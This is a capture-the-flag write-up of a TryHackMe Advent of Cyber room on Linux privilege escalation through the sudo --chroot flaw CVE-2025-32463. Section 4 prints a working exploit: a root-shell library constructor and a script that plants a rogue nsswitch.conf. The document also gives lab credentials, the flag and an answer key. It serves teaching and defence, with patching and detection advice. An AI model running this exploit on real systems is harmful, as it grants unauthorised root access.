---
event: TryHackMe Advent of Cyber 2026
day: 21
room: Privilege Escalation
category: Red Team
status: done
points:
date: 2026-12-22
tags:
  - ctf/thm-aoc
  - red-team
  - privilege-escalation
  - linux
  - sudo
  - cve-2025-32463
  - suid
  - enumeration
  - chroot
---

# Day 21 · Privilege Escalation

> [!info] Challenge
> **TryHackMe Advent of Cyber 2026** · Day 21
> The final stand. Echo's own partner, Techo, has swapped the white hat for a black one and quietly reclaimed **root** on `techo-relay`, the grid relay box McSkidy fought to take back weeks ago. We already hold a foothold: a low-privilege login as `bandit-hunter`. A foothold is not control. The files that say where Techo went next sit behind root-only permissions, so the whole room is one climb: from an ordinary account up to root, on a box we are already on.
> Two machines: the target `techo-relay` (`10.48.137.7`) and the AttackBox `10.48.161.77`.

![Room](images/d21-room.png)

### Learning objectives

- What privilege escalation is, and why a foothold isn't ownership
- How a trusted, privileged component (`sudo`) becomes the route to root
- Enumerate a box to find and confirm a weakness before exploiting it
- Escalate from an ordinary user to root with CVE-2025-32463, verify it, and understand the fix

---

## 1 · Foothold vs ownership

We log in over SSH with the credentials we were given:

```bash
ssh bandit-hunter@10.48.137.7
# password: CatchMeIfYouCan
```

That gets us a shell, but only as `bandit-hunter`. A **foothold** lets us run commands as one ordinary user. **Ownership** lets us read, change or destroy anything on the system. **Privilege escalation** is the bridge between the two: abusing a flaw or a leftover misconfiguration to move from a low-permission account to a higher one.

The climb has two directions:

| Direction | Move | Example |
|---|---|---|
| **Vertical** | Straight up to a higher permission level | ordinary user → root |
| **Horizontal** | Sideways to another account at the same level | one user → another user's files |

Techo holds **root**, not a peer account, so stopping him needs the vertical kind.

![Privilege escalation ladder](images/d21-ladder.png)

---

## 2 · The SUID mechanism

Normally a program runs with the privileges of whoever launched it. The **SUID** (set user ID) bit changes that: the program runs with the privileges of the file's **owner** instead. You can spot it in a listing:

```bash
ls -l /usr/bin/passwd
```

```text
-rwsr-xr-x 1 root root 64152 May 30  2024 /usr/bin/passwd
```

The `s` where you'd expect an `x` means SUID is set. Because `/usr/bin/passwd` is owned by root, any user who runs it briefly gains root's power, just long enough to update their password file. That's deliberate and safe. It turns dangerous when a SUID program can be tricked into running arbitrary commands, because then anyone who runs it becomes root.

> [!note] The capital-S detail
> A lowercase `s` (`-rwsr-xr-x`) means SUID is set **and** the file is executable. A capital `S` would mean SUID is set but the file is **not** executable, so the bit does nothing useful.

Two famous examples of trusted tools turned into a way in:

| Name | CVE | What it abused |
|---|---|---|
| **PwnKit** | CVE-2021-4034 | `pkexec` (polkit), shipped by default, hiding since 2009 |
| **Baron Samedit** | CVE-2021-3156 | `sudo` argument parsing, root with no password |

The pattern: the route to root was not an exotic kernel exploit. It was a trusted, everyday tool with a hidden flaw.

![Task 2 answers](images/d21-task2-answers.png)

---

## 3 · Finding the weakness

The first question any attacker asks is "who am I right now?"

```bash
id
```

```text
uid=1001(bandit-hunter) gid=1001(bandit-hunter) groups=1001(bandit-hunter)
```

An ordinary user. No special groups, and no `sudo` group membership. Keep that in mind, it becomes the punchline.

Now the fact the room turns on, the `sudo` version:

```bash
sudo --version
```

```text
Sudo version 1.9.15p5
```

`1.9.15p5` sits inside the vulnerable range for **CVE-2025-32463**, which affects `sudo` releases **1.9.14 through 1.9.17**. It's scored **9.3 critical** by the CVE assigner (NVD rates it 7.8 High, because an attacker needs a local account first, which is exactly the position we're in).

Then the part that looks like a dead end:

```bash
sudo -l
```

```text
[sudo] password for bandit-hunter:
Sorry, user bandit-hunter may not run sudo on techo-relay.
```

![Enumeration: id, sudo version, sudo -l](images/d21-enum.png)

On an ordinary box, `may not run sudo` means `sudo` is a dead end for this account. Here it does not, and understanding why is the heart of the vulnerability.

### Why CVE-2025-32463 hands out root

Picture `sudo` as a guard checking ID at a restricted door. This guard has a bad habit: he starts reading your paperwork while you're still walking through the doorway, **before** he's confirmed you're allowed in. Hand him a stack you wrote yourself, with an instruction buried inside that reads "give this person the master key," and because he's still holding it while he reads, he follows the instruction before he reaches the part where he should have turned you away.

That ordering mistake, checking too late, is exactly what CVE-2025-32463 abuses. The abused option is `--chroot` (short form `-R`):

| Step | What happens |
|---|---|
| `--chroot DIR` | Tells `sudo` to treat `DIR` as the fake root of the filesystem |
| The flaw | `sudo` resolves paths **inside** that user-controlled fake root **before** it checks the sudoers policy that should authorise the request |
| The lever | So `sudo` reads *our* config files and loads *our* code, and never once checks whether `bandit-hunter` was allowed to run anything |

`sudo` is itself a **SUID-root binary**, so when it loads our code during that early path resolution, our code runs with root's privileges.

![Task 3 answers](images/d21-task3-answers.png)

---

## 4 · The climb

Echo left two files in the home directory rather than a dozen fragile commands by hand: `library.c`, the source for a rogue shared object, and `exploit.sh`, the driver script that builds the trap and pulls the trigger. Read them before running (`nano library.c`, `nano exploit.sh`; exit with Ctrl + X).

### library.c — the payload

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

One function, marked as a **constructor**, so it runs automatically the instant the library is loaded, before any other code gets a chance. It calls `setreuid(0,0)` and `setregid(0,0)` to become root, then launches `/bin/bash`.

### exploit.sh — staging the trap

```bash
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```

| Step | What it does |
|---|---|
| 1 | Creates a scratch directory and builds a fake root inside it, copying `/etc/group` in so group lookups keep resolving normally |
| 2 | Plants a malicious **`nsswitch.conf`** in that fake root, telling the system to look up passwords from a directory we own |
| 3 | Compiles `library.c` into a rogue shared object named to match that lookup (`libnss_/woot1337.so.2`) |
| 4 | Fires the trigger: `sudo -R woot woot`, pointing `sudo`'s chroot resolution at our fake root so it loads the rogue library, and its constructor runs with root's privileges |

The config file that makes `sudo` load our library is **`nsswitch.conf`** (the Name Service Switch config, which decides where the system looks up users, groups and passwords).

![library.c source](images/d21-library-c.png)

### Running it

From the home directory:

```bash
cd ~
./exploit.sh
root@techo-relay:/#
```

Watch the prompt. The `$` that marks an ordinary user became a `#`, and the username in front is now `root`.

### Confirm root and grab the flag

Never trust a changed prompt alone. Run the same enumeration command from Task 3 and compare:

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root),1001(bandit-hunter)
```

In Task 3, `id` returned `uid=1001(bandit-hunter)`. Now it reads `uid=0(root)`, with `bandit-hunter`'s old group trailing along as a supplementary group. UID 0 is the all-powerful account, and we are it.

```bash
cat /root/flag.txt
```

```text
THM{Priv_escing_to_the_grid}
```

![Root shell and the flag](images/d21-root-flag.png)

Root on Techo's relay box means full control: the grid override he planted is ours to reverse, and we can read what he staged and trace where he went next.

---

## ✅ Answers

| Task | Question | Answer |
|---|---|---|
| 2 | The all-powerful Linux account, user ID 0 | `root` |
| 2 | The command Baron Samedit abused | `sudo` |
| 2 | SUID runs with the privileges of the file's ___ | `owner` |
| 2 | Moving straight up to the admin account is ___ privilege escalation | `vertical` |
| 3 | The `sudo` version on the box | `1.9.15p5` |
| 3 | Which `sudo` option CVE-2025-32463 abuses to escalate | `--chroot` |
| 3 | Filename of the malicious config the exploit plants | `nsswitch.conf` |
| 3 | The `sudo` release that fixed CVE-2025-32463 | `1.9.17p1` |
| 4 | Flag from `/root/flag.txt` | `THM{Priv_escing_to_the_grid}` |

---

## 💡 Lessons

> [!tip]- Click to expand
> - **Enumerate, understand, exploit, verify.** The specific bug changes from box to box; that order doesn't. Read the `sudo` version and `sudo -l` before firing anything.
> - `may not run sudo` is not always a dead end. CVE-2025-32463 escalates even an account that is **not** in the sudoers file, because the flaw fires before the policy check.
> - SUID means a program runs as its **owner**. A SUID-root binary that can be tricked into running your code hands out root. `sudo` is itself SUID-root.
> - `--chroot` lets the attacker control the filesystem root `sudo` resolves paths against. The bug is one of **ordering**: resolve-before-check.
> - The payload rides in on a library constructor (`__attribute__((constructor))`), which runs automatically on load, before the program's own logic. Loading the library is enough.
> - **Understand the flaw before running it.** That's what separates an operator from someone blindly pasting a script.
>
> **Defence**
> - The real fix is to **patch**. CVE-2025-32463 was fixed in **`sudo 1.9.17p1`**, so upgrading past the 1.9.14–1.9.17 range closes this exact door.
> - **Least privilege** keeps a single foothold from becoming a full takeover. Had this box been patched and hardened, the climb would have stopped at the foothold.
>
> **SOC angle**
> - A non-privileged user compiling code (`gcc`) and then calling `sudo -R`/`sudo --chroot` is a strong privilege-escalation signal. Alert on `sudo` runs with `--chroot`/`-R` from accounts that have no sudo rights.
> - Watch for a process whose real UID jumps from a normal user to 0 with a `bash` child, and for new `libnss_*.so` files written under `/tmp` staging directories.
> - Inventory `sudo` versions across the fleet. A box in the 1.9.14–1.9.17 range is exposed until it reaches 1.9.17p1 — this goes straight into vulnerability management.
> - A foothold account you thought was harmless (no sudo, no special groups) is still a launch pad. Decommission unused accounts and old relay boxes instead of leaving them live.
